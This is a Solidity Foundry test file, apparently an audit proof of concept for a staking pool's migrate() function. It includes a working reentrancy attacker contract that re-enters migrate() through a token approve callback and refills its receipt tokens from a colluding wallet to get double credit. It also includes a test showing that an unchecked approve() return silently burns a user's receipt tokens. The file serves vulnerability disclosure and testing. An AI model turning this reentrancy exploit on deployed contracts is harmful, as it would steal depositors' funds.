// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {SatlayerPool} from "../src/SatlayerPool.sol";
import {ReceiptToken} from "../src/ReceiptToken.sol";

interface IApproveCallback {
    function onApproveCallback() external;
}

/// @notice ERC20 mock supporting approve callback ([H-01]) and false return on approve ([L-01])
contract MockHookERC20 {
    string public name = "Mock Staking Token";
    string public symbol = "MST";
    uint8 public decimals = 18;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public callbackTarget;
    bool public inCallback;
    bool public returnFalseOnApprove;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function setCallbackTarget(address _target) external {
        callbackTarget = _target;
    }

    function setReturnFalseOnApprove(bool _flag) external {
        returnFalseOnApprove = _flag;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        if (returnFalseOnApprove) {
            return false;
        }
        allowance[msg.sender][spender] = amount;

        if (callbackTarget != address(0) && !inCallback) {
            inCallback = true;
            IApproveCallback(callbackTarget).onApproveCallback();
            inCallback = false;
        }
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");
        if (msg.sender != from) {
            require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
            allowance[from][msg.sender] -= amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Mock migrator that pulls available allowance and records credited migration amounts
contract MockMigrator {
    uint256 public migrateCallCount;
    uint256 public totalMigratedCredited;

    function migrate(
        address user,
        string calldata,
        address[] calldata tokens,
        uint256[] calldata amounts
    ) external {
        migrateCallCount++;
        for (uint256 i = 0; i < tokens.length; i++) {
            totalMigratedCredited += amounts[i];
            uint256 avail = MockHookERC20(tokens[i]).allowance(msg.sender, address(this));
            uint256 pullAmount = avail < amounts[i] ? avail : amounts[i];
            if (pullAmount > 0) {
                MockHookERC20(tokens[i]).transferFrom(msg.sender, user, pullAmount);
            }
        }
    }
}

/// @notice Malicious staker contract re-entering SatlayerPool.migrate() during approve()
contract ReentrantAttacker is IApproveCallback {
    SatlayerPool public pool;
    MockHookERC20 public token;
    address public helper;
    bool public attacked;

    constructor(address _pool, address _token, address _helper) {
        pool = SatlayerPool(_pool);
        token = MockHookERC20(_token);
        helper = _helper;
    }

    function executeAttack() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(token);
        pool.migrate(tokens, "attacker_satlayer_mainnet");
    }

    function onApproveCallback() external override {
        if (!attacked) {
            attacked = true;
            uint256 unburnedReceiptBalance = pool.getUserTokenBalance(address(token), address(this));
            console2.log("Re-entering migrate() while receipt balance is still:", unburnedReceiptBalance);

            address[] memory tokens = new address[](1);
            tokens[0] = address(token);
            pool.migrate(tokens, "attacker_satlayer_mainnet");

            // Replenish receipt token from colluding wallet before outer burn() executes
            ReceiptToken receipt = ReceiptToken(pool.tokenMap(address(token)));
            receipt.transferFrom(helper, address(this), 100 ether);
        }
    }
}

contract SatlayerPoolReentrancyTest is Test {
    SatlayerPool internal pool;
    MockHookERC20 internal stakingToken;
    MockMigrator internal migrator;
    ReentrantAttacker internal attacker;

    address internal victim = makeAddr("victim");
    address internal attackerHelper = makeAddr("attackerHelper");

    function setUp() public {
        stakingToken = new MockHookERC20();
        migrator = new MockMigrator();

        address[] memory tokensAllowed = new address[](1);
        tokensAllowed[0] = address(stakingToken);

        uint256[] memory caps = new uint256[](1);
        caps[0] = 10_000 ether;

        string[] memory names = new string[](1);
        names[0] = "SatLayer Receipt MST";

        string[] memory symbols = new string[](1);
        symbols[0] = "slMST";

        pool = new SatlayerPool(tokensAllowed, caps, names, symbols);
        pool.setMigrator(address(migrator));

        attacker = new ReentrantAttacker(address(pool), address(stakingToken), attackerHelper);

        // Victim deposits 300 ether
        stakingToken.mint(victim, 300 ether);
        vm.startPrank(victim);
        stakingToken.approve(address(pool), 300 ether);
        pool.depositFor(address(stakingToken), victim, 300 ether);
        vm.stopPrank();

        // Attacker deposits 100 ether
        stakingToken.mint(address(attacker), 100 ether);
        vm.startPrank(address(attacker));
        stakingToken.approve(address(pool), 100 ether);
        pool.depositFor(address(stakingToken), address(attacker), 100 ether);
        vm.stopPrank();

        // Helper deposits 100 ether and approves attacker for receipt token
        stakingToken.mint(attackerHelper, 100 ether);
        vm.startPrank(attackerHelper);
        stakingToken.approve(address(pool), 100 ether);
        pool.depositFor(address(stakingToken), attackerHelper, 100 ether);
        ReceiptToken(pool.tokenMap(address(stakingToken))).approve(address(attacker), 100 ether);
        vm.stopPrank();
    }

    /// @notice Proves [H-01]: Reentrancy during approve() bypasses CEI and executes migrate() twice
    function test_ReentrancyInMigrateBypassesCEI() public {
        stakingToken.setCallbackTarget(address(attacker));

        attacker.executeAttack();

        console2.log("Total migrate() calls executed:", migrator.migrateCallCount());
        console2.log("Total tokens credited         :", migrator.totalMigratedCredited());

        assertEq(migrator.migrateCallCount(), 2, "Reentrancy executed migrate twice in one tx");
        assertEq(migrator.totalMigratedCredited(), 200 ether, "200 ether credited across reentrant frames");
    }

    /// @notice Proves [L-01]: False return from ERC20.approve() is ignored, burning user receipt tokens silently
    function test_UncheckedApproveBurnsReceiptSilentlyOnFailure() public {
        stakingToken.setReturnFalseOnApprove(true);

        address[] memory tokens = new address[](1);
        tokens[0] = address(stakingToken);

        vm.prank(victim);
        pool.migrate(tokens, "victim_satlayer_mainnet");

        uint256 remainingReceipt = pool.getUserTokenBalance(address(stakingToken), victim);
        uint256 grantedAllowance = stakingToken.allowance(address(pool), address(migrator));

        console2.log("Victim remaining receipt balance:", remainingReceipt);
        console2.log("Granted migrator allowance      :", grantedAllowance);

        assertEq(remainingReceipt, 0, "Victim receipt tokens were burned despite failed approve");
        assertEq(grantedAllowance, 0, "Allowance remained 0 because approve returned false");
        assertEq(stakingToken.balanceOf(victim), 0, "Victim received 0 underlying tokens");
    }
}
